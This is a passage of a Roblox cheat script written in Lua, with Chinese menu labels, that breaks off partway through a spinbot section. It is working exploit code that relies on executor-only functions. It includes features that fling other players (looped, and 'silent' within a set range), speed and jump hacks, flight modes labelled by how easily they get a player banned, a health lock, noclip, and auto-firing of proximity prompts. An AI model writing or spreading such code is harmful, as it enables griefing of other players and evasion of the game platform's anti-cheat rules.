            XPHUBNotification:Notification({
                Title = _Title,
                Text = _Text,
                Icon = "rbxassetid://18941716391",
                Duration = Time
            })
        end
        if Targets[1] then
            for _, x in next, Targets do
                local p, ab = Fling.GetPlayer(x, Player, AllBool)
                AllBool = ab
            end
        else
            return
        end

        if AllBool then
            for _, x in next, Players:GetPlayers() do
                if x ~= Player then
                    Fling.SkidFling(x, Player, AllBool, Message)
                end
            end
        end
        for _, x in next, Targets do
            local TPlayer, ab = Fling.GetPlayer(x, Player, AllBool)
            AllBool = ab
            if TPlayer and TPlayer ~= Player then
                Fling.SkidFling(TPlayer, Player, AllBool, Message)
            elseif not TPlayer and not AllBool then
                Message("未获取到玩家或工具", "已停止", 5)
            end
        end
end} end)
safe("w",function() return sec_T8:AddToggle{"循环甩飞",false,function(state)
        if LS.playernamedied == nil then return end
        getgenv().autofling = state
        task.spawn(function()
            while getgenv().autofling do
                pcall(function()
                    local Targets = {}
                    if LS.playernamedied == "所有人" then
                        for _, player in pairs(Players:GetPlayers()) do
                            if player ~= Players.LocalPlayer then
                                table.insert(Targets, player.Name)
                            end
                        end
                    else
                        local targetPlayer = Utils.getPlayerByName(LS.playernamedied)
                        if targetPlayer then
                            table.insert(Targets, targetPlayer.Name)
                        else
                            table.insert(Targets, LS.playernamedied)
                        end
                    end
                    if #Targets == 0 then return end
                    local Player  = Players.LocalPlayer
                    local AllBool = false
                    if Targets[1] then
                        for _, x in next, Targets do
                            local p, ab = Fling.GetPlayer(x, Player, AllBool)
                            AllBool = ab
                        end
                    else
                        return
                    end

                    if AllBool then
                        for _, x in next, Players:GetPlayers() do
                            if x ~= Player then
                                Fling.SkidFling(x, Player, AllBool, function() end)
                            end
                        end
                    end
                    for _, x in next, Targets do
                        local TPlayer, ab = Fling.GetPlayer(x, Player, AllBool)
                        AllBool = ab
                        if TPlayer and TPlayer ~= Player then
                            Fling.SkidFling(TPlayer, Player, AllBool, function() end)
                        end
                    end
                end)
                task.wait(0.2)
            end
        end)
    end} end)
about:AddSeparator()
local silentFlingEnabled = false
local flingStrength      = 50000
local flingRange         = 30
safe("w",function() return sec_T8:AddToggle{"静默甩飞",false,function(state)
        silentFlingEnabled = state
        WindUI:Notify({ Title = "静默甩飞", Content = state and "已开启" or "已关闭", Duration = 2 })
    end} end)
safe("w",function() return sec_T8:AddSlider{"甩飞力度",10000,200000,30000,function(val)
        flingStrength = val
    end} end)
safe("w",function() return sec_T8:AddSlider{"甩飞范围",10,200,30,function(val)
        flingRange = val
    end} end)
do
    local RunService  = game:GetService("RunService")
    local Players     = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer
    task.spawn(function()
        while true do
            RunService.Heartbeat:Wait()
            if not silentFlingEnabled then
                continue
            end

            local char = LocalPlayer.Character
            local hum  = char and char:FindFirstChildOfClass("Humanoid")
            local hrp  = char and char:FindFirstChild("HumanoidRootPart")
            if hum and hrp then
                hum.PlatformStand = false
                hum.Sit = false
                hum.AutoRotate = true
                local state = hum:GetState()
                if state == Enum.HumanoidStateType.Physics or
                    state == Enum.HumanoidStateType.FallingDown or
                    state == Enum.HumanoidStateType.Ragdoll then
                    hum:ChangeState(Enum.HumanoidStateType.GettingUp)
                end
            end

            if hrp and hum then
                local currentVel = hrp.AssemblyLinearVelocity
                hum:ChangeState(Enum.HumanoidStateType.Running)
                local safeY = math.clamp(currentVel.Y, -100, 100)
                hrp.AssemblyAngularVelocity = Vector3.new(flingStrength, flingStrength, flingStrength)
                hrp.AssemblyLinearVelocity = Vector3.new(currentVel.X * 1.5, safeY + 20, currentVel.Z * 1.5)
                RunService.RenderStepped:Wait()
                if hrp then
                    hrp.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
                    hrp.AssemblyLinearVelocity = Vector3.new(currentVel.X * 1.2, safeY, currentVel.Z * 1.2)
                end
            end

            local myPos = hrp and hrp.Position or Vector3.new()
            for _, other in ipairs(Players:GetPlayers()) do
                if other ~= LocalPlayer and other.Character then
                    local otherHrp = other.Character:FindFirstChild("HumanoidRootPart")
                    if otherHrp then
                        local dist = (otherHrp.Position - myPos).Magnitude
                        if dist <= flingRange then
                            for _, part in ipairs(other.Character:GetDescendants()) do
                                if part:IsA("BasePart") then
                                    part.CanCollide = false
                                end
                            end
                            otherHrp.AssemblyAngularVelocity = Vector3.new(flingStrength * 1.5, flingStrength * 1.5, flingStrength * 1.5)
                            otherHrp.AssemblyLinearVelocity = (otherHrp.Position - myPos).Unit * flingStrength / 100 + Vector3.new(0, 50, 0)
                        end
                    end
                end
            end
        end
    end)
end

end
do
    local tab_T9 = safe("tab",function() return Window:AddTab{"玩家","grid"} end)
    local sec_T9 = tab_T9 and safe("sec",function() return tab_T9:AddSection("玩家") end)
    local about = sec_T9 or ({})
local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local config = {
        Enabled = false,
        Speed = 200,
        Connection = nil
    }

    local function getCharacter()
        return LocalPlayer and LocalPlayer.Character
    end

    local function getHumanoid()
        local char = getCharacter()
        return char and char:FindFirstChildOfClass("Humanoid")
    end

    local function getRootPart()
        local char = getCharacter()
        return char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso"))
    end

    local function startMoveLoop()
        if config.Connection then config.Connection:Disconnect() end

        config.Connection = RunService.Heartbeat:Connect(function()
            if not config.Enabled then return end

            local hum = getHumanoid()
            local root = getRootPart()

            if not hum or not root or hum.Health <= 0 then return end

            local moveDir = hum.MoveDirection
            if moveDir.Magnitude > 0 then
                local speedFactor = config.Speed * 0.1

                if speedFactor > 4 then speedFactor = 4 end

                root.CFrame = root.CFrame + (moveDir * speedFactor)

                pcall(function()
                    root.AssemblyLinearVelocity = moveDir * config.Speed
                end)
            end
        end)
    end

    local function stopMoveLoop()
        if config.Connection then
            config.Connection:Disconnect()
            config.Connection = nil
        end
        local root = getRootPart()
        if root then
            pcall(function() root.AssemblyLinearVelocity = Vector3.zero end)
        end
    end

    safe("w",function() return sec_T9:AddToggle{"修改移速",false,function(Value)
            config.Enabled = Value
            if Value then
                startMoveLoop()
            else
                stopMoveLoop()
            end
        end} end)

    safe("w",function() return sec_T9:AddSlider{"设置移速",16,600,200,function(Value)
            config.Speed = Value
        end} end)

    LocalPlayer.CharacterAdded:Connect(function()
        task.wait(1)
        if config.Enabled then
            stopMoveLoop()
            startMoveLoop()
        end
    end)
end)

    about:AddSeparator()
run = function(func) func() end
run(function()
    _G.Jump = {
        Enabled = false,
        JumpPower = 50,
        Mode = "CFrame",
        Multiplier = 1,
        InfJ = false,
        Connection = nil,
        InfJConnection = nil,
        JumpRequestConnection = nil
    }

    local Players          = game:GetService("Players")
    local UserInputService = game:GetService("UserInputService")
    local RunService       = game:GetService("RunService")
    local LocalPlayer      = Players.LocalPlayer

    local function getCharacter()
        if LocalPlayer and LocalPlayer.Character then
            return LocalPlayer.Character
        end
        return nil
    end

    local function getHumanoid()
        local char = getCharacter()
        if char then
            return char:FindFirstChildOfClass("Humanoid")
        end
        return nil
    end

    local function getRootPart()
        local char = getCharacter()
        if char then
            return char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
        end
        return nil
    end

    local function checkGrounded()
        local humanoid = getHumanoid()
        if humanoid then
            return humanoid:GetState() == Enum.HumanoidStateType.Landed or
                humanoid:GetState() == Enum.HumanoidStateType.Running or
                    humanoid:GetState() == Enum.HumanoidStateType.Walking
        end
        return false
    end

    local function performJump()
        local humanoid = getHumanoid()
        local rootPart = getRootPart()
        if not humanoid or not rootPart or humanoid.Health <= 0 then return end
        local jumpHeight = _G.Jump.JumpPower * _G.Jump.Multiplier * 0.1
        rootPart.CFrame = rootPart.CFrame + Vector3.new(0, jumpHeight, 0)
    end

    local function setupJumpRequest()
        if _G.Jump.JumpRequestConnection then
            _G.Jump.JumpRequestConnection:Disconnect()
            _G.Jump.JumpRequestConnection = nil
        end

        if not _G.Jump.Enabled then return end
        _G.Jump.JumpRequestConnection = UserInputService.JumpRequest:Connect(function()
            if not _G.Jump.Enabled then return end
            local humanoid = getHumanoid()
            if not humanoid or humanoid.Health <= 0 then return end
            if not _G.Jump.InfJ then
                if not checkGrounded() then return end
            end

            performJump()
        end)
    end

    local function startJumpLoop()
        if _G.Jump.Connection then
            _G.Jump.Connection:Disconnect()
            _G.Jump.Connection = nil
        end

        if not _G.Jump.Enabled then return end
        setupJumpRequest()
    end

    local function stopJumpLoop()
        if _G.Jump.Connection then
            _G.Jump.Connection:Disconnect()
            _G.Jump.Connection = nil
        end

        if _G.Jump.InfJConnection then
            _G.Jump.InfJConnection:Disconnect()
            _G.Jump.InfJConnection = nil
        end

        if _G.Jump.JumpRequestConnection then
            _G.Jump.JumpRequestConnection:Disconnect()
            _G.Jump.JumpRequestConnection = nil
        end
    end
    LocalPlayer.CharacterAdded:Connect(function()
        task.wait(1)
        if _G.Jump.Enabled then
            stopJumpLoop()
            startJumpLoop()
        end
    end)

    _G.JumpFunctions = {
        start = startJumpLoop,
        stop = stopJumpLoop
    }
end)

run(function()
    safe("w",function() return sec_T9:AddToggle{"开启/关闭跳跃",false,function(Value)
            _G.Jump.Enabled = Value
            if Value then
                _G.JumpFunctions.start()
            else
                _G.JumpFunctions.stop()
            end
        end} end)
    safe("w",function() return sec_T9:AddSlider{"设置跳跃高度",50,400,50,function(Value)
            _G.Jump.JumpPower = Value
        end} end)
    safe("w",function() return sec_T9:AddSlider{"设置跳跃倍数",1,10,1,function(Value)
            _G.Jump.Multiplier = Value
        end} end)
    safe("w",function() return sec_T9:AddToggle{"无限跳跃",false,function(Value)
            _G.Jump.InfJ = Value
        end} end)
end)

    about:AddSeparator()
local flyConfig = {
    isWarpFlying = false,
    flySpeed = 30,
    microStepConn = nil,
    healthLockConn = nil,
    diedConn = nil,
    MICRO_STEP_INTERVAL = 0.001,
    MAX_STEP_SIZE = 10,
    hrp = nil,
    hum = nil,
    showQuickSwitch = false,
    lockQuickSwitch = false,
    savedQuickPosition = UDim2.new(0, 10, 0.5, -25),
    flightMode = "传送"
}

local ControlModule     = require(lp.PlayerScripts:WaitForChild("PlayerModule")):GetControls()
local quickGui          = nil
local quickButton       = nil
local rainbowConnection = nil
run = function(func) func() end
run(function()
    _G.FlyConfig = {
        flyToggle = false,
        flySpeed = 30,
        flying = false,
        connections = {}
    }
end)

run(function()
    _G.FlyServices = {
        UserInputService = game:GetService("UserInputService"),
        Players = game:GetService("Players"),
        RunService = game:GetService("RunService"),
        Workspace = game:GetService("Workspace"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    local Players          = _G.FlyServices.Players
    local UserInputService = _G.FlyServices.UserInputService
    local RunService       = _G.FlyServices.RunService
    local Workspace        = _G.FlyServices.Workspace
    local LocalPlayer      = _G.FlyServices.LocalPlayer
    local config           = _G.FlyConfig

    local function cleanUp()
        config.flying = false
        for _, conn in pairs(config.connections) do
            if conn then conn:Disconnect() end
        end
        config.connections = {}
        local char = LocalPlayer.Character
        if char then
            local humanoid = char:FindFirstChildOfClass("Humanoid")
            local root     = char:FindFirstChild("HumanoidRootPart")
            if humanoid then humanoid.PlatformStand = false end
            if root then
                for _, v in ipairs({"BodyVelocity", "BodyGyro"}) do
                    local part = root:FindFirstChild(v)
                    if part then part:Destroy() end
                end
            end
        end
        Workspace.CurrentCamera.CameraType = Enum.CameraType.Custom
    end

    local function setupFly()
        local char = LocalPlayer.Character
        if not char then return end
        local root     = char:WaitForChild("HumanoidRootPart")
        local humanoid = char:FindFirstChildOfClass("Humanoid")
        if not root or not humanoid then return end
        local bv = Instance.new("BodyVelocity")
        bv.Parent = root
        bv.MaxForce = Vector3.new(9e9, 9e9, 9e9)
        local bg = Instance.new("BodyGyro")
        bg.Parent = root
        bg.MaxTorque = Vector3.new(9e9, 9e9, 9e9)
        bg.P = 9e4
        local CONTROL = {F = 0, B = 0, L = 0, R = 0, Q = 0, E = 0}
        config.connections.keyDown = UserInputService.InputBegan:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.Keyboard then
                local key = input.KeyCode.Name
                if key == "W" then CONTROL.F = config.flySpeed
                elseif key == "S" then CONTROL.B = -config.flySpeed
                elseif key == "A" then CONTROL.L = -config.flySpeed
                elseif key == "D" then CONTROL.R = config.flySpeed
                elseif key == "E" then CONTROL.Q = config.flySpeed * 2
                elseif key == "Q" then CONTROL.E = -config.flySpeed * 2
                end
            end
        end)

        config.connections.keyUp = UserInputService.InputEnded:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.Keyboard then
                local key = input.KeyCode.Name
                if key == "W" then CONTROL.F = 0
                elseif key == "S" then CONTROL.B = 0
                elseif key == "A" then CONTROL.L = 0
                elseif key == "D" then CONTROL.R = 0
                elseif key == "E" then CONTROL.Q = 0
                elseif key == "Q" then CONTROL.E = 0
                end
            end
        end)

        if UserInputService.TouchEnabled then
            local controlModule = require(LocalPlayer.PlayerScripts:WaitForChild("PlayerModule"):WaitForChild("ControlModule"))
            config.connections.render = RunService.RenderStepped:Connect(function()
                local direction = controlModule:GetMoveVector()
                bv.Velocity = (Workspace.CurrentCamera.CFrame.RightVector * direction.X -
                    Workspace.CurrentCamera.CFrame.LookVector * direction.Z) * config.flySpeed
                bg.CFrame = Workspace.CurrentCamera.CoordinateFrame
            end)
        else
            config.connections.render = RunService.RenderStepped:Connect(function()
                local cam     = Workspace.CurrentCamera
                local moveVec = (cam.CFrame.lookVector * (CONTROL.F + CONTROL.B)) +
                    ((cam.CFrame * CFrame.new(CONTROL.L + CONTROL.R,
                        (CONTROL.F + CONTROL.B + CONTROL.Q + CONTROL.E) * 0.2, 0).p) - cam.p)
                bv.Velocity = moveVec
                bg.CFrame = cam.CoordinateFrame
            end)
        end
        humanoid.PlatformStand = true
        Workspace.CurrentCamera.CameraType = Enum.CameraType.Track
        config.flying = true
    end
    _G.FlyModule = {
        cleanUp = cleanUp,
        setupFly = setupFly,
        setSpeed = function(speed)
            config.flySpeed = speed
        end,
        getState = function()
            return config.flyToggle
        end
    }
end)

local function clearFlyRes()
    pcall(function()
        if flyConfig.microStepConn then task.cancel(flyConfig.microStepConn); flyConfig.microStepConn = nil end
        if flyConfig.healthLockConn then task.cancel(flyConfig.healthLockConn); flyConfig.healthLockConn = nil end
        if flyConfig.diedConn then flyConfig.diedConn:Disconnect(); flyConfig.diedConn = nil end
        if flyConfig.hrp and flyConfig.hum then flyConfig.hum:ChangeState(Enum.HumanoidStateType.Running) end
    end)
end

local function microStepLoop()
    local hrp       = flyConfig.hrp
    local targetPos = hrp.Position
    local lastTime  = tick()
    while flyConfig.isWarpFlying do
        local now      = tick()
        local dt       = math.min(now - lastTime, 0.1)
        lastTime = now
        local mv       = ControlModule:GetMoveVector()
        local cf       = workspace.CurrentCamera.CFrame
        local moveDir  = (cf.LookVector * -mv.Z) + (cf.RightVector * mv.X)
        local vertical = 0
        if uis:IsKeyDown(Enum.KeyCode.Space) then vertical = 1
        elseif uis:IsKeyDown(Enum.KeyCode.LeftControl) then vertical = -1 end
        local totalDelta = (moveDir + Vector3.new(0, vertical, 0)) * flyConfig.flySpeed * dt
        targetPos = targetPos + totalDelta
        local currentPos = hrp.Position
        local remaining  = targetPos - currentPos
        local distance   = remaining.Magnitude
        if distance > 0 then
            local steps   = math.ceil(distance / flyConfig.MAX_STEP_SIZE)
            local stepVec = remaining / steps
            for i = 1, steps do
                if not flyConfig.isWarpFlying then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        else
            hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
            hrp.Velocity = Vector3.zero
        end
        if flyConfig.hum then flyConfig.hum:ChangeState(Enum.HumanoidStateType.Climbing) end
        task.wait(flyConfig.MICRO_STEP_INTERVAL)
    end
end

local function healthLockLoop()
    while flyConfig.isWarpFlying do
        if flyConfig.hum and flyConfig.hum.Health < flyConfig.hum.MaxHealth then
            flyConfig.hum.Health = flyConfig.hum.MaxHealth
        end
        run.Heartbeat:Wait()
    end
end

local function onDied()
    if flyConfig.hum and flyConfig.isWarpFlying then
        flyConfig.hum.Health = flyConfig.hum.MaxHealth
        flyConfig.hum:ChangeState(Enum.HumanoidStateType.Running)
        pcall(function() flyConfig.hum.Parent = lp.Character end)
    end
end

function startWarpFly()
    if flyConfig.isWarpFlying then return end

    if _G.FlyConfig.flying then
        stopBodyFly()
    end
    local char = lp.Character
    if not char then return end
    flyConfig.hrp = char:FindFirstChild("HumanoidRootPart")
    flyConfig.hum = char:FindFirstChild("Humanoid")
    if not flyConfig.hrp or not flyConfig.hum then return end
    flyConfig.isWarpFlying = true
    flyConfig.hum:ChangeState(Enum.HumanoidStateType.Climbing)
    flyConfig.microStepConn = task.spawn(microStepLoop)
    flyConfig.healthLockConn = task.spawn(healthLockLoop)
    flyConfig.diedConn = flyConfig.hum.Died:Connect(onDied)
    updateQuickButtonView()
    if flightToggle and type(flightToggle.SetState) == "function" then
        flightToggle:SetState(true)
    end
end

function stopWarpFly()
    flyConfig.isWarpFlying = false
    clearFlyRes()
    updateQuickButtonView()
    if flightToggle and type(flightToggle.SetState) == "function" and not _G.FlyConfig.flying then
        flightToggle:SetState(false)
    end
end

function startBodyFly()
    if _G.FlyConfig.flying then return end

    if flyConfig.isWarpFlying then
        stopWarpFly()
    end
    _G.FlyConfig.flyToggle = true
    _G.FlyModule.setupFly()
    updateQuickButtonView()
    if flightToggle and type(flightToggle.SetState) == "function" then
        flightToggle:SetState(true)
    end
end

function stopBodyFly()
    _G.FlyConfig.flyToggle = false
    _G.FlyModule.cleanUp()
    updateQuickButtonView()
    if flightToggle and type(flightToggle.SetState) == "function" and not flyConfig.isWarpFlying then
        flightToggle:SetState(false)
    end
end

function startFlight()
    if flyConfig.flightMode == "传送" then
        startWarpFly()
    else
        startBodyFly()
    end
end

function stopFlight()
    if flyConfig.flightMode == "传送" then
        stopWarpFly()
    else
        stopBodyFly()
    end
end

function updateQuickButtonView()
    if not quickButton then return end
    if flyConfig.isWarpFlying or _G.FlyConfig.flying then
        quickButton.Text = "飞行: 开"
        quickButton.TextColor3 = Color3.fromRGB(0, 255, 0)
    else
        quickButton.Text = "飞行: 关"
        quickButton.TextColor3 = Color3.fromRGB(255, 0, 0)
    end
end

local function getRainbowColor()
    local hue = tick() % 5 / 5
    return Color3.fromHSV(hue, 1, 1)
end

local function startRainbowAnimation()
    if rainbowConnection then
        rainbowConnection:Disconnect()
        rainbowConnection = nil
    end

    if not quickButton then return end
    local stroke = quickButton:FindFirstChild("RainbowStroke")
    if not stroke then return end
    rainbowConnection = RunService.RenderStepped:Connect(function()
        if not stroke or not stroke.Parent then
            if rainbowConnection then
                rainbowConnection:Disconnect()
                rainbowConnection = nil
            end
            return
        end
        local hue = tick() % 5 / 5
        stroke.Color = Color3.fromHSV(hue, 1, 1)
    end)
end

function destroyQuickSwitch()
    if rainbowConnection then
        rainbowConnection:Disconnect()
        rainbowConnection = nil
    end

    if quickGui then
        quickGui:Destroy()
        quickGui = nil
        quickButton = nil
    end
end

function createQuickSwitch()
    destroyQuickSwitch()
    if not flyConfig.showQuickSwitch then return end
    quickGui = Instance.new("ScreenGui")
    quickGui.Name = "FlightQuickSwitch"
    quickGui.ResetOnSpawn = false
    quickGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    quickGui.Parent = game:GetService("CoreGui")
    quickButton = Instance.new("TextButton")
    quickButton.Name = "FlightButton"
    quickButton.Size = UDim2.new(0, 80, 0, 35)
    quickButton.Position = flyConfig.savedQuickPosition
    quickButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    quickButton.BackgroundTransparency = 0.4
    quickButton.BorderSizePixel = 0
    quickButton.Font = Enum.Font.GothamSemibold
    quickButton.TextSize = 12
    quickButton.TextWrapped = true
    quickButton.Parent = quickGui
    if flyConfig.lockQuickSwitch then
        quickButton.Active = false
        quickButton.Draggable = false
        quickButton.Selectable = false
    else
        quickButton.Active = true
        quickButton.Draggable = true
        quickButton.Selectable = true
    end

    local buttonCorner = Instance.new("UICorner")
    buttonCorner.CornerRadius = UDim.new(0, 8)
    buttonCorner.Parent = quickButton
    local buttonStroke = Instance.new("UIStroke")
    buttonStroke.Name = "RainbowStroke"
    buttonStroke.Thickness = 1.5
    buttonStroke.Color = Color3.fromRGB(255, 0, 0)
    buttonStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    buttonStroke.LineJoinMode = Enum.LineJoinMode.Round
    buttonStroke.Parent = quickButton
    updateQuickButtonView()
    startRainbowAnimation()
    quickButton.MouseButton1Click:Connect(function()
        if flyConfig.flightMode == "传送" then
            if flyConfig.isWarpFlying then
                stopWarpFly()
            else
                startWarpFly()
            end
        else
            if _G.FlyConfig.flying then
                stopBodyFly()
            else
                startBodyFly()
            end
        end
    end)

    quickButton:GetPropertyChangedSignal("Position"):Connect(function()
        if not flyConfig.lockQuickSwitch then
            flyConfig.savedQuickPosition = quickButton.Position
        end
    end)
end

function updateQuickSwitchLock()
    if not quickButton then return end
    if flyConfig.lockQuickSwitch then
        quickButton.Active = false
        quickButton.Draggable = false
        quickButton.Selectable = false
        quickButton.Position = flyConfig.savedQuickPosition
    else
        quickButton.Active = true
        quickButton.Draggable = true
        quickButton.Selectable = true
    end
end

local function bindCharacter()
    local char = lp.Character
    if char then
        flyConfig.hrp = char:FindFirstChild("HumanoidRootPart")
        flyConfig.hum = char:FindFirstChild("Humanoid")
        stopWarpFly()
        char.AncestryChanged:Connect(function(_, parent)
            if not parent then stopWarpFly() end
        end)
    else
        lp.CharacterAdded:Connect(function(char)
            flyConfig.hrp = char:WaitForChild("HumanoidRootPart")
            flyConfig.hum = char:WaitForChild("Humanoid")
            stopWarpFly()
            char.AncestryChanged:Connect(function(_, parent)
                if not parent then stopWarpFly() end
            end)
            if flyConfig.isWarpFlying then
                task.wait(0.5)
                startWarpFly()
            end
        end)
    end
end

bindCharacter()
safe("w",function() return sec_T9:AddToggle{"开启/关闭飞行",false,function(v)
        if v then
            startFlight()
        else
            stopFlight()
        end
    end} end)
safe("w",function() return sec_T9:AddSlider{"设置飞行速度",1,1000,30,function(v)
        flyConfig.flySpeed = v
        _G.FlyConfig.flySpeed = v

        if flyConfig.isWarpFlying then

        elseif _G.FlyConfig.flying then
            _G.FlyModule.cleanUp()
            _G.FlyModule.setupFly()
        end
    end} end)
safe("w",function() return sec_T9:AddDropdown{Name="飞行模式",Options={"传送", "物理[易封禁]"},Default="传送",Multi=false,Callback=function(v)
        local wasFlying = flyConfig.isWarpFlying or _G.FlyConfig.flying

        flyConfig.flightMode = v
        updateQuickButtonView()

        if wasFlying then

            if flyConfig.isWarpFlying then
                stopWarpFly()
            end
            if _G.FlyConfig.flying then
                stopBodyFly()
            end

            startFlight()
        end
    end} end)
safe("w",function() return sec_T9:AddToggle{"显示飞行悬浮窗",false,function(v)
        flyConfig.showQuickSwitch = v
        if v then
            createQuickSwitch()
        else
            destroyQuickSwitch()
        end
    end} end)
safe("w",function() return sec_T9:AddToggle{"锁定悬浮窗位置",false,function(v)
        flyConfig.lockQuickSwitch = v
        updateQuickSwitchLock()
    end} end)
lp.CharacterAdded:Connect(function()
    task.wait(0.5)
    if flyConfig.isWarpFlying then startWarpFly() end
    if _G.FlyConfig.flyToggle then _G.FlyModule.setupFly() end
end)

local noclipConnection = nil
safe("w",function() return sec_T9:AddToggle{"穿墙",false,function(state)
        if state then
            if noclipConnection then
                noclipConnection:Disconnect()
                noclipConnection = nil
            end
            noclipConnection = game:GetService("RunService").Stepped:Connect(function()
                local character = game:GetService("Players").LocalPlayer.Character
                if character then
                    for _, v in pairs(character:GetChildren()) do
                        if v:IsA("BasePart") then
                            v.CanCollide = false
                        end
                    end
                end
            end)
        else
            if noclipConnection then
                noclipConnection:Disconnect()
                noclipConnection = nil
            end
            local character = game:GetService("Players").LocalPlayer.Character
            if character then
                for _, v in pairs(character:GetChildren()) do
                    if v:IsA("BasePart") then
                        v.CanCollide = true
                    end
                end
            end
        end
end} end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
end
do
    local tab_T10 = safe("tab",function() return Window:AddTab{"互动","grid"} end)
    local sec_T10 = tab_T10 and safe("sec",function() return tab_T10:AddSection("互动") end)
    local InteractTab = sec_T10 or ({})
    local autoInteractEnabled  = false
    local autoInteractDistance = 10
    safe("w",function() return sec_T10:AddInput{"互动距离","输入","10",function(text)
            local dist = tonumber(text)
            if dist and dist > 0 then autoInteractDistance = dist end
        end} end)
    safe("w",function() return sec_T10:AddToggle{"自动互动",false,function(state)
            autoInteractEnabled = state
            if state then
                task.spawn(function()
                    while autoInteractEnabled do
                        local character = lp.Character
                        if character and character:FindFirstChild("HumanoidRootPart") then
                            local playerPos = character.HumanoidRootPart.Position
                            for _, desc in ipairs(ws:GetDescendants()) do
                                if desc:IsA("ProximityPrompt") then
                                    local objPos = desc.Parent and desc.Parent:IsA("BasePart") and desc.Parent.Position
                                    if objPos then
                                        local dist = (playerPos - objPos).Magnitude
                                        if dist <= autoInteractDistance then fireproximityprompt(desc) end
                                    else
                                        fireproximityprompt(desc)
                                    end
                                end
                            end
                        end
                        task.wait(0.25)
                    end
                end)
            end
        end} end)
    InteractTab:AddSeparator()
    run = function(func) func() end
run(function()
    local fastInteractEnabled   = false
    local customHoldDuration    = 0
    local promptAddedConnection = nil
    local promptList            = {}
    local cleanupTask           = nil

    local function cleanPromptList()
        local newList = {}
        for _, prompt in ipairs(promptList) do
            if prompt and prompt.Parent and prompt:IsA("ProximityPrompt") then
                table.insert(newList, prompt)
            end
        end
        promptList = newList
    end

    local function updateAllPrompts(duration)
        cleanPromptList()
        for _, prompt in ipairs(promptList) do
            if prompt and prompt.Parent then
                pcall(function() prompt.HoldDuration = duration end)
            end
        end
        for _, v in ipairs(ws:GetDescendants()) do
            if v:IsA("ProximityPrompt") then
                local found = false
                for _, existing in ipairs(promptList) do
                    if existing == v then
                        found = true
                        break
                    end
                end
                if not found then
                    table.insert(promptList, v)
                    pcall(function() v.HoldDuration = duration end)
                end
            end
        end
    end

    local function refreshAllPrompts()
        if not fastInteractEnabled then return end
        local duration = customHoldDuration
        cleanPromptList()
        for _, prompt in ipairs(promptList) do
            if prompt and prompt.Parent then
                pcall(function() prompt.HoldDuration = duration end)
            end
        end
        local allPrompts = ws:GetDescendants()
        for _, v in ipairs(allPrompts) do
            if v:IsA("ProximityPrompt") then
                local found = false
                for _, existing in ipairs(promptList) do
                    if existing == v then
                        found = true
                        break
                    end
                end
                if not found then
                    table.insert(promptList, v)
                    pcall(function() v.HoldDuration = duration end)
                else
                    pcall(function() v.HoldDuration = duration end)
                end
            end
        end
    end

    local function stopCleanupTask()
        if cleanupTask then
            task.cancel(cleanupTask)
            cleanupTask = nil
        end
    end

    local function startCleanupTask()
        stopCleanupTask()
        cleanupTask = task.spawn(function()
            while true do
                task.wait(1)
                if fastInteractEnabled then
                    cleanPromptList()
                end
            end
        end)
    end

    safe("w",function() return sec_T10:AddInput{"互动时间","输入","0",function(text)
            local dur = tonumber(text)
            if dur and dur >= 0 then
                customHoldDuration = dur
                if fastInteractEnabled then
                    refreshAllPrompts()
                end
            end
        end} end)
    safe("w",function() return sec_T10:AddToggle{"快速互动",false,function(state)
            fastInteractEnabled = state
            if promptAddedConnection then
                promptAddedConnection:Disconnect()
                promptAddedConnection = nil
            end

            if state then
                refreshAllPrompts()
                startCleanupTask()
                promptAddedConnection = game:GetService("ProximityPromptService").PromptAdded:Connect(function(prompt)
                    if prompt and prompt:IsA("ProximityPrompt") then
                        pcall(function() prompt.HoldDuration = customHoldDuration end)
                        table.insert(promptList, prompt)
                    end
                end)
            else
                stopCleanupTask()
                for _, v in ipairs(ws:GetDescendants()) do
                    if v:IsA("ProximityPrompt") then
                        pcall(function() v.HoldDuration = 0.5 end)
                    end
                end
                promptList = {}
            end
    end} end)
    ws.DescendantAdded:Connect(function(desc)
        if fastInteractEnabled and desc:IsA("ProximityPrompt") then
            pcall(function() desc.HoldDuration = customHoldDuration end)
            table.insert(promptList, desc)
        end
    end)
end)

end
do
local tab_T11 = safe("tab",function() return Window:AddTab{"旋转","grid"} end)
local sec_T11 = tab_T11 and safe("sec",function() return tab_T11:AddSection("旋转") end)
local run = function(func) func() end

run(function()
    local Players    = game:GetService("Players")
    local RunService = game:GetService("RunService")

    local plr = Players.LocalPlayer

    local bin = {
        targetSpeed   = 10,
        currentSpeed  = 0,
        rampEnabled   = false,
        rampTime      = 1.5,
        progress      = 0,
        stopThreshold = 0.5,
        spinbotActive = false,
        mode = "传送旋转",
        direction = 1,
        axis = "Y",
        connection = nil,
        renderConn = nil,
        teleportConn = nil,
        visualAngle = 0,
        lastTime = 0,
    }

    local function getHRP()
        local char = plr.Character
        return char and char:FindFirstChild("HumanoidRootPart"),
               char and char:FindFirstChild("Humanoid")
    end

    local function makeRotationCF(angle)
        if bin.axis == "X" then
            return CFrame.Angles(angle, 0, 0)
        elseif bin.axis == "Y" then
            return CFrame.Angles(0, angle, 0)
        elseif bin.axis == "Z" then
            return CFrame.Angles(0, 0, angle)
        end
        return CFrame.identity
    end

    local function applyVisualRotation(root, angle)
        local base = CFrame.new(root.Position)
        if bin.axis == "X" then
            root.CFrame = base * CFrame.Angles(angle, 0, 0)
        elseif bin.axis == "Y" then
            root.CFrame = base * CFrame.Angles(0, angle, 0)
        elseif bin.axis == "Z" then
            root.CFrame = base * CFrame.Angles(0, 0, angle)
        end
    end

    local function stopTeleport()
        if bin.teleportConn then
            bin.teleportConn:Disconnect()
            bin.teleportConn = nil
        end
    end

